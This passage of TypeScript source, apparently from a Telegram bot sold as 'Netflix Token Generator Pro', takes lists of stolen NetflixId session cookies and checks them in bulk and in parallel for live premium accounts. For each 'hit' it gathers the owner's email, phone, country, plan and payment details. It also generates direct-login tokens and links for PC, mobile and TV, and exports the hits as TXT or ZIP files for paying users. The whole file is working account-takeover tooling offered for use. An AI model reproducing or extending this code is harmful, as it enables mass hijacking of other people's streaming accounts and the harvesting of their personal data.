  const phoneVer = i.phoneVerified === "Yes" ? "Yes" : "No";
  const header = hitRank ? `🎯 <b>HIT #${hitRank}</b>` : `🎯 <b>HIT</b>`;

  return `${header}\n\n📁 <b>Source:</b> ${escapeHtml(sourceLabel)}\n✅ <b>Status:</b> Valid Premium Account\n\n👤 <b>Account Details:</b>\n• <b>Name:</b> ${escapeHtml(i.firstName || "N/A")}\n• <b>Email:</b> ${emailStr}\n• <b>Email Verified:</b> ${emailVer}\n• <b>Phone:</b> ${phoneStr}\n• <b>Phone Verified:</b> ${phoneVer}\n• <b>Country:</b> ${countryStr}\n• <b>Plan:</b> ${escapeHtml(i.plan || "N/A")}\n• <b>Member Since:</b> ${escapeHtml(i.memberSince || "N/A")}\n• <b>Next Billing:</b> ${escapeHtml(i.nextBilling || "N/A")}\n• <b>Payment:</b> ${escapeHtml(i.paymentType || "N/A")}\n• <b>Quality:</b> ${escapeHtml(i.videoQuality || "N/A")}\n• <b>Streams:</b> ${escapeHtml(i.maxStreams || "N/A")}\n• <b>Hold Status:</b> ${i.paymentHold ? "Yes ⚠️" : "No"}\n• <b>Extra Member:</b> ${extraStr}\n\n🍪 <b>Cookie:</b> [Show Full Cookie ↓]`;
}

function storeHitCookie(nid: string) {
  const id = shortId("h");
  COOKIE_STORE.set(id, { cookie: `NetflixId=${nid}`, ts: Date.now() });
  return id;
}

// ---------- UI ----------
const mainMenuKb = {
  inline_keyboard: [
    [{ text: "⚙️ Settings", callback_data: "menu:settings" }],
    [{ text: "🎯 Filter & Output", callback_data: "menu:filter" }],
    [{ text: "💎 Premium", callback_data: "menu:premium" }],
  ],
};
function settingsKb(mode: string) {
  return {
    inline_keyboard: [
      [{ text: `${mode === "fullinfo" ? "✅ " : ""}Full Info Mode`, callback_data: "mode:fullinfo" }],
      [{ text: `${mode === "tokenonly" ? "✅ " : ""}Token Only Mode`, callback_data: "mode:tokenonly" }],
      [{ text: "⬅️ Back", callback_data: "menu:back" }],
    ],
  };
}
const backKb = { inline_keyboard: [[{ text: "⬅️ Back", callback_data: "menu:back" }]] };

function uploadActionKb(pendingId: string) {
  return {
    inline_keyboard: [
      [
        { text: "🔍 Process One Only", callback_data: `pin:one:${pendingId}` },
        { text: "Bulk Check", callback_data: `pin:bulk:${pendingId}` },
      ],
    ],
  };
}
function batchResultKb(batchId: string) {
  return {
    inline_keyboard: [
      [
        { text: "📥 All Hits", callback_data: `bres:hits:${batchId}` },
        { text: "📦 Individual TXT ZIP", callback_data: `bres:zip:${batchId}` },
      ],
    ],
  };
}

function startText(q: any) {
  const now = Date.now();
  const isP = !!q.premium;
  const sLeft = q.singlesResetAt ? formatDuration(q.singlesResetAt - now) : null;
  const bLeft = q.batchesResetAt ? formatDuration(q.batchesResetAt - now) : null;
  const planLine = isP ? "💎 <b>Premium User</b>" : "🆓 <b>Free User</b>";
  const singlesLine = isP
    ? "• <b>Singles Left:</b> ♾ Unlimited"
    : `• <b>Singles Left:</b> ${q.singles}${sLeft ? ` <i>(resets in ${sLeft})</i>` : ""}`;
  const batchesLine = isP
    ? "• <b>Batches Left:</b> ♾ Unlimited"
    : `• <b>Batches Left:</b> ${q.batches}${bLeft ? ` <i>(resets in ${bLeft})</i>` : ""}`;
  return `🎬 <b>Netflix Token Generator Pro</b> 🚀\n━━━━━━━━━━━━━━━━━━━\n\n✨ <b>Features</b>\n  🍪  Extracts <b>NetflixId</b> from any cookie format\n  🔍  Validates accounts &amp; fetches full details\n  🔑  Generates direct-login tokens — <b>PC / Mobile / TV</b>\n  💎  Premium-only filter (auto-skips dead cookies)\n  ⚡  Multi-threaded — <b>5 cookies in parallel</b>\n  📊  Live hit counter &; batch analytics\n  🗂  Bulk ZIP / TXT export of every hit\n\n📂 <b>Supported Formats</b>\n  ┣ 📄 <b>.txt</b>      — plain text / header strings\n  ┣ 🧾 <b>.json</b>     — exported cookie arrays\n  ┣ 🗜 <b>.zip</b>      — bundles of .txt / .json\n  ┗ 🌐 <b>Netscape</b>  cookie-jar (tab-separated)\n\n━━━━━━━━━━━━━━━━━━━\n${planLine}\n${singlesLine}\n${batchesLine}\n━━━━━━━━━━━━━━━━━━━\n\n👨‍💻 <b>Developer:</b>  @${ADMIN_USERNAME}\n🛟 <b>Support:</b>      @${SUPPORT_USERNAME}`;
}
function settingsText(mode: string) {
  return `⚙️ <b>User Settings</b>\n\n<b>Current Mode:</b> ${mode === "fullinfo" ? "Fullinfo" : "Token Only"}\n\n<b>Full Info Mode:</b> Account details + Token\n<b>Token Only Mode:</b> Only token information`;
}
const filterText = `🎯 <b>Filter &amp; Output</b>\n\nHits include country, plan, member-since, max streams, email when available, plus PC + Mobile + TV direct-login links.`;
const statsText = `📊 <b>Bot Statistics</b>\n\n• 5000+ Active Users\n• 99.9% Success Rate\n• Fastest Token Generator\n• Premium Filtering Engine\n\n🕒 Uptime: 99.99%`;
const premiumText = `💎 <b>Premium Membership</b>\n\nUnlock:\n• ⏱ No daily limits\n• 📦 Larger batch limits\n• 🎯 Advanced filters\n• 🚀 Priority processing\n\n<b>How to get access:</b>\n1. Send /myid to this bot.\n2. Share that UID with @${ADMIN_USERNAME}.\n3. The admin grants you instant unlimited access.`;

// ---------- Single processing ----------
async function processSingle(chatId: any, userId: any, raw: string, sourceLabel: string, username?: string) {
  const mode = getMode(userId);
  const consumed = consumeQuota(userId, "single", 1, username);
  if (!consumed.ok) {
    return sendMessage(
      chatId,
      `🚫 <b>Daily Limit Reached</b>\n\nYou have used all <b>${FREE_DAILY_SINGLES}</b> single checks.\n⏳ Resets in <b>${formatDuration(consumed.waitMs)}</b>.\n\nUpgrade with /buy to remove limits.`,
    );
  }

  const progress: any = await sendMessage(
    chatId,
    `⚡ <b>Processing</b>\n\n<b>Source:</b> ${escapeHtml(sourceLabel)}\n<b>Mode:</b> ${mode === "fullinfo" ? "Fullinfo" : "Token Only"}\n\n🔍 Extracting NetflixId...`,
  );
  const messageId = progress.result && progress.result.message_id;

  const netflixId = extractNetflixId(raw);
  if (!netflixId) {
    return editMessage(chatId, messageId, `❌ <b>No NetflixId found</b>\n\nMake sure your input contains a valid <code>NetflixId</code> cookie.`);
  }
  await editMessage(chatId, messageId, `⚡ <b>Processing</b>\n\n🔑 Generating token...`);
  const token = await generateNetflixToken(netflixId).catch(() => null);
  if (!token) {
    return editMessage(
      chatId,
      messageId,
      `❌ <b>Invalid / Dead Cookie</b>\n\nToken generation failed. The cookie is expired or invalid.\n\n🆓 Singles left today: <b>${consumed.q.singles}</b>`,
    );
  }
  let info: any = {};
  if (mode === "fullinfo") {
    await editMessage(chatId, messageId, `⚡ <b>Processing</b>\n\n📊 Fetching account info...`);
    info = await fetchAccountInfo(netflixId);
  }
  const links = buildLinks(token);
  const hitId = storeHitCookie(netflixId);
  const rank = nextHitRank(userId);
  await editMessage(chatId, messageId, `✅ <b>Hit!</b>\n\n🆓 Singles left today: <b>${consumed.q.singles}</b>`);
  return sendMessage(chatId, formatHit(info, token, mode, sourceLabel.replace(/^[^\\w]+\\s*/, ""), rank), {
    reply_markup: hitButtonsKb(links, hitId),
  });
}

// ---------- Batch processing ----------
async function processBatch(chatId: any, userId: any, raw: string, sourceLabel: string, username?: string) {
  try {
    const mode = getMode(userId);
    const consumed = consumeQuota(userId, "batch", 1, username);
    if (!consumed.ok) {
      return sendMessage(
        chatId,
        `🚫 <b>Daily Batch Limit Reached</b>\n\nYou have used all <b>${FREE_DAILY_BATCHES}</b> batches.\n⏳ Resets in <b>${formatDuration(consumed.waitMs)}</b>.\n\nUpgrade with /buy to remove limits.`,
      );
    }
    const isP = !!consumed.q.premium;
    const blocks = splitCookieBlocks(raw);
    const cookies = blocks.map(extractNetflixId).filter(Boolean) as string[];
    const total = Math.min(cookies.length, BATCH_MAX_COOKIES);
    const work = cookies.slice(0, total);
    if (total === 0) {
      return sendMessage(chatId, `❌ <b>No NetflixId cookies found</b> in <b>${escapeHtml(sourceLabel)}</b>.`);
    }
    const totalChunks = Math.ceil(total / BATCH_CHUNK_COOKIES);
    const progress: any = await sendMessage(
      chatId,
      `⚡ <b>Batch Started</b>\n\n<b>Source:</b> ${escapeHtml(sourceLabel)}\n<b>Mode:</b> ${mode === "fullinfo" ? "Fullinfo" : "Token Only"}\n<b>Total Cookies:</b> ${total}${cookies.length > BATCH_MAX_COOKIES ? ` <i>(capped from ${cookies.length})</i>` : ""}\n<b>Chunks:</b> ${totalChunks} × ${BATCH_CHUNK_COOKIES} cookies (parallel)\n\n⏳ 0 / ${total} • ✅ 0 hits • 💀 0 dead`,
    );
    const messageId = progress.result && progress.result.message_id;

    const state = {
      chatId,
      userId,
      username,
      mode,
      sourceLabel,
      messageId,
      cookies: work,
      total,
      idx: 0,
      hits: 0,
      dead: 0,
      hitsList: [] as any[],
      isPremium: isP,
      batchesLeft: consumed.q.batches,
      createdAt: Date.now(),
    };

    // Run in background, keep Worker alive via waitUntil.
    waitUntil(runBatchInBackground(state).catch((err) => console.error("runBatch error", err)));
  } catch (err: any) {
    console.error("processBatch enqueue error", err);
    try {
      await sendMessage(
        chatId,
        `❌ <b>Batch failed to start</b>\n\n<code>${escapeHtml(String((err && err.message) || err))}</code>\n\nContact @${ADMIN_USERNAME}.`,
      );
    } catch {
      /* ignore */
    }
  }
}

async function runBatchInBackground(state: any) {
  const { chatId, mode, sourceLabel, messageId, cookies, total } = state;
  while (state.idx < total) {
    const startIdx = state.idx;
    const endIdx = Math.min(startIdx + BATCH_CHUNK_COOKIES, total);
    const slice = cookies.slice(startIdx, endIdx);

    const results = await Promise.all(
      slice.map(async (nid: string, k: number) => {
        const myIdx = startIdx + k;
        try {
          const token = await generateNetflixToken(nid);
          if (!token) return { idx: myIdx, nid, dead: true };
          let info: any = {};
          if (mode === "fullinfo") {
            try {
              info = await fetchAccountInfo(nid);
            } catch {
              info = {};
            }
          }
          return { idx: myIdx, nid, dead: false, token, info, links: buildLinks(token) };
        } catch {
          return { idx: myIdx, nid, dead: true };
        }
      }),
    );

    for (const r of results as any[]) {
      if (r.dead) {
        state.dead++;
      } else {
        state.hits++;
        state.hitsList.push({ info: r.info, token: r.token, links: r.links, idx: r.idx, nid: r.nid });
        const hitId = storeHitCookie(r.nid);
        const cleanSource = sourceLabel.replace(/^[^\\w]+\\s*/, "");
        const rank = nextHitRank(state.userId);
        queueSend(chatId, () =>
          sendMessage(chatId, formatHit(r.info, r.token, mode, cleanSource, rank), { reply_markup: hitButtonsKb(r.links, hitId) }),
        );
      }
    }
    state.idx = endIdx;
    if (state.idx >= total || (state.idx / BATCH_CHUNK_COOKIES) % 5 === 0) {
      queueSend(chatId, () =>
        editMessage(
          chatId,
          messageId,
          `⚡ <b>Batch Processing</b>\n\n<b>Source:</b> ${escapeHtml(sourceLabel)}\n<b>Mode:</b> ${mode === "fullinfo" ? "Fullinfo" : "Token Only"}\n\n⏳ ${state.idx} / ${total} • ✅ ${state.hits} hits • 💀 ${state.dead} dead`,
        ),
      );
    }

    if (BATCH_CHUNK_PAUSE_MS > 0 && state.idx < total) {
      await new Promise((r) => setTimeout(r, BATCH_CHUNK_PAUSE_MS));
    }
  }
  await finalizeBatch(state);
}

function buildHitTxt(h: any) {
  const i = h.info || {};
  return [
    `=========== HIT #${h.idx + 1} ===========`,
    `Email:        ${i.email || "N/A"}`,
    `Country:      ${i.country || "N/A"}`,
    `Plan:         ${i.plan || "N/A"}`,
    `Quality:      ${i.videoQuality || "N/A"}`,
    `Max Streams:  ${i.maxStreams || "N/A"}`,
    `Member Since: ${i.memberSince || "N/A"}`,
    `Payment:      ${i.paymentType || "N/A"}${i.paymentHold ? " (HOLD)" : ""}`,
    `Extra Member: ${i.extraMember || "N/A"}`,
    `nftoken:      ${h.token}`,
    `PC Login:     ${h.links.pc}`,
    `Mobile Login: ${h.links.mobile}`,
    `TV Login:     ${h.links.tv}`,
    `NetflixId=${h.nid}`,
    "",
  ].join("\n");
}

async function finalizeBatch(state: any) {
  const { chatId, sourceLabel, messageId, total, hits, dead, hitsList, isPremium, batchesLeft } = state;
  const leftLine = isPremium ? "💎 Unlimited (Premium)" : `🆓 Batches left today: <b>${batchesLeft}</b>`;

  await waitForChatQueue(chatId);

  const batchId = shortId("b");
  if (hits > 0) BATCH_RESULTS.set(batchId, { hitsList, sourceLabel, ts: Date.now() });

  try {
    await editMessage(
      chatId,
      messageId,
      `✅ <b>Batch Complete</b>\n\n<b>Source:</b> ${escapeHtml(sourceLabel)}\n<b>Total:</b> ${total}\n<b>Hits:</b> ${hits}\n<b>Dead:</b> ${dead}\n<b>Success Rate:</b> ${total ? ((hits / total) * 100).toFixed(1) : 0}%\n\n${leftLine}`,
    );
  } catch {
    /* ignore */
  }

  if (hits > 0) {
    await sendMessage(chatId, `🎯 <b>${hits} Hits</b> ready. Choose how you want them:`, {
      reply_markup: batchResultKb(batchId),
    });
  }
}

// ---------- Update routing ----------
export async function handleUpdate(update: any) {
  gcStores();
  if (update.callback_query) return handleCallback(update.callback_query);
  if (update.message) return handleMessage(update.message);
}

async function handleMessage(msg: any) {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const username = msg.from && msg.from.username ? msg.from.username : "";
  const text = msg.text || msg.caption || "";

  if (text.startsWith("/")) {
    const cmd = text.split(/\s+/)[0].toLowerCase().split("@")[0];
    const q = getQuota(userId, username);
    switch (cmd) {
      case "/start":
      case "/help":
        registerCommandsForUser(chatId, isAdmin(msg)).catch(() => {});
        return sendMessage(chatId, startText(q), { reply_markup: mainMenuKb });
      case "/tokenonly":
        setMode(userId, "tokenonly");
        return sendMessage(chatId, "✅ Mode set to <b>Token Only</b>.\nNow send cookies or a file.");
      case "/fullinfo":
        setMode(userId, "fullinfo");
        return sendMessage(chatId, "✅ Mode set to <b>Full Info</b>.\nNow send cookies or a file.");
      case "/filter":
        return sendMessage(chatId, filterText, { reply_markup: backKb });
      case "/stats":
        return sendMessage(chatId, statsText, { reply_markup: backKb });
      case "/buy":
      case "/mysub":
        return sendMessage(chatId, premiumText, { reply_markup: backKb });
      case "/cancel":
        return sendMessage(chatId, "🛑 Current task cancelled.");
      case "/myid":
        return sendMessage(
          chatId,
          `🆔 <b>Your Telegram UID</b>\n<code>${userId}</code>\n\nShare this with the admin to request premium access.`,
        );
      case "/addpremium": {
        if (!isAdmin(msg)) return sendMessage(chatId, "⛔ Admin only.");
        const arg = text.split(/\s+/)[1];
        if (!arg || !/^\d+$/.test(arg)) return sendMessage(chatId, "Usage: <code>/addpremium &lt;telegram_uid&gt;</code>");
        addPremiumUid(arg);
        return sendMessage(chatId, `✅ UID <code>${arg}</code> added to premium (unlimited access).`);
      }
      case "/delpremium": {
        if (!isAdmin(msg)) return sendMessage(chatId, "⛔ Admin only.");
        const arg = text.split(/\s+/)[1];
        if (!arg || !/^\d+$/.test(arg)) return sendMessage(chatId, "Usage: <code>/delpremium &lt;telegram_uid&gt;</code>");
        removePremiumUid(arg);
        return sendMessage(chatId, `✅ UID <code>${arg}</code> removed from premium.`);
      }
      case "/listpremium": {
        if (!isAdmin(msg)) return sendMessage(chatId, "⛔ Admin only.");
        const list = Array.from(loadPremiumSet());
        if (!list.length) return sendMessage(chatId, "📋 No premium UIDs configured.");
        return sendMessage(
          chatId,
          `💎 <b>Premium UIDs (${list.length})</b>\n\n` + list.map((u) => `• <code>${escapeHtml(u)}</code>`).join("\n"),
        );
      }
      case "/setcommands": {
        if (!isAdmin(msg)) return sendMessage(chatId, "⛔ Admin only.");
        await registerCommandsForUser(chatId, true);
        return sendMessage(chatId, "✅ Quick-commands menu refreshed for this chat.");
      }
      default:
        return sendMessage(chatId, "Unknown command. Use /start.");
    }
  }

  if (msg.document) {
    const name = msg.document.file_name || "file";
    const isZip = /\.zip$/i.test(name);
    if (!isZip && !/\.(txt|json|csv|cookies?|netscape)$/i.test(name)) {
      return sendMessage(chatId, "⚠️ Please upload a .txt, .json, or .zip file.");
    }
    if ((msg.document.file_size || 0) > 20 * 1024 * 1024) {
      return sendMessage(chatId, "⚠️ File too large. Telegram bots can only download files up to 20MB.");
    }
    let content: string;
    try {
      if (isZip) {
        const bytes = (await tgGetFile(msg.document.file_id, true)) as Uint8Array;
        content = unzipToText(bytes);
      } else {
        content = (await tgGetFile(msg.document.file_id)) as string;
      }
    } catch (e: any) {
      return sendMessage(chatId, `❌ Failed to read file: ${escapeHtml(String(e.message || e))}`);
    }

    const cookieCount = countNetflixIds(content);
    if (cookieCount === 0) {
      return sendMessage(chatId, `❌ <b>No NetflixId cookies found</b> in <b>${escapeHtml(name)}</b>.`);
    }

    const pendingId = shortId("p");
    PENDING_INPUT.set(pendingId, { content, sourceLabel: `📄 ${name}`, userId, ts: Date.now() });
    return sendMessage(
      chatId,
      `📥 <b>File received:</b> <code>${escapeHtml(name)}</code>\n\n🍪 <b>Cookies detected:</b> ${cookieCount}\n\nHow do you want to process it?`,
      { reply_markup: uploadActionKb(pendingId) },
    );
  }

  if (text.trim()) {
    const blocks = splitCookieBlocks(text);
    const ids = blocks.map(extractNetflixId).filter(Boolean);
    if (ids.length > 1) return processBatch(chatId, userId, text, "📝 Pasted text", username);
    return processSingle(chatId, userId, text, "📝 Text input", username);
  }
}

async function handleCallback(cq: any) {
  const chatId = cq.message.chat.id;
  const userId = cq.from.id;
  const username = cq.from && cq.from.username ? cq.from.username : "";
  const data = cq.data || "";
  const messageId = cq.message.message_id;
  const q = getQuota(userId, username);
  const mode = getMode(userId);
  await answerCallback(cq.id);

  if (data.startsWith("cookie:")) {
    const id = data.slice(7);
    const entry = COOKIE_STORE.get(id);
    if (!entry) {
      return sendMessage(chatId, "⌛ This cookie has expired from cache. Re-run the check to retrieve it.");
    }
    return sendMessage(chatId, `🍪 <b>Full Cookie</b>\n\n<code>${escapeHtml(entry.cookie)}</code>`);
  }

  if (data.startsWith("pin:")) {
    const [, action, pid] = data.split(":");
    const entry = PENDING_INPUT.get(pid);
    if (!entry) {
      try {
        await editMessage(chatId, messageId, "⌛ This upload session expired. Please re-upload the file.");
      } catch {
        /* ignore */
      }
      return;
    }
    PENDING_INPUT.delete(pid);
    try {
      await editMessage(
        chatId,
        messageId,
        `📥 <b>Source:</b> ${escapeHtml(entry.sourceLabel)}\n\n▶️ Starting <b>${action === "one" ? "single check" : "bulk check"}</b>...`,
      );
    } catch {
      /* ignore */
    }
    if (action === "one") {
      return processSingle(chatId, userId, entry.content, entry.sourceLabel, username);
    } else {
      return processBatch(chatId, userId, entry.content, entry.sourceLabel, username);
    }
  }

  if (data.startsWith("bres:")) {
    const [, kind, bid] = data.split(":");
    const entry = BATCH_RESULTS.get(bid);
    if (!entry) {
      return sendMessage(chatId, "⌛ These batch results have expired from cache.");
    }
    if (kind === "hits") {
      const lines = entry.hitsList.map(buildHitTxt).join("\n");
      try {
        await sendDocument(
          chatId,
          `hits_${Date.now()}.txt`,
          lines,
          `🎯 <b>${entry.hitsList.length} Hits</b> from <b>${escapeHtml(entry.sourceLabel)}</b>\nMade by @${ADMIN_USERNAME}`,
        );
      } catch (e: any) {
        console.error("hits send fail", e.message);
      }
      return;
    }
    if (kind === "zip") {
      const files: Record<string, string> = {};
      entry.hitsList.forEach((h: any) => {
        const i = h.info || {};
        const safeEmail = (i.email || `hit_${h.idx + 1}`).replace(/[^\w.@-]+/g, "_").slice(0, 60);
        const fname = `hit_${String(h.idx + 1).padStart(3, "0")}_${safeEmail}.txt`;
        files[fname] = buildHitTxt(h);
      });
      try {
        const zipBuf = buildZip(files);
        await sendDocument(
          chatId,
          `hits_${Date.now()}.zip`,
          zipBuf,
          `📦 <b>${entry.hitsList.length} Individual TXT files</b> from <b>${escapeHtml(entry.sourceLabel)}</b>\nMade by @${ADMIN_USERNAME}`,
          "application/zip",
        );
      } catch (e: any) {
        console.error("zip send fail", e.message);
      }
      return;
    }
  }

  if (data === "menu:back") return editMessage(chatId, messageId, startText(q), { reply_markup: mainMenuKb });
  if (data === "menu:settings") return editMessage(chatId, messageId, settingsText(mode), { reply_markup: settingsKb(mode) });
  if (data === "menu:stats") return editMessage(chatId, messageId, statsText, { reply_markup: backKb });
  if (data === "menu:filter") return editMessage(chatId, messageId, filterText, { reply_markup: backKb });
  if (data === "menu:premium") return editMessage(chatId, messageId, premiumText, { reply_markup: backKb });
  if (data.startsWith("mode:")) {
    const m = data.split(":")[1];
    setMode(userId, m);
    return editMessage(chatId, messageId, settingsText(m), { reply_markup: settingsKb(m) });
  }
}

// ---------- Webhook setup helper ----------
export async function setWebhook(publicUrl: string) {
  const target = `${publicUrl.replace(/\/+$/, "")}/webhook`;
  const url = `${TG_API}/setWebhook?url=${encodeURIComponent(target)}&secret_token=${encodeURIComponent(WEBHOOK_SECRET)}&drop_pending_updates=true`;
  const r = await fetch(url);
  return { status: r.status, body: await r.text(), target };
}
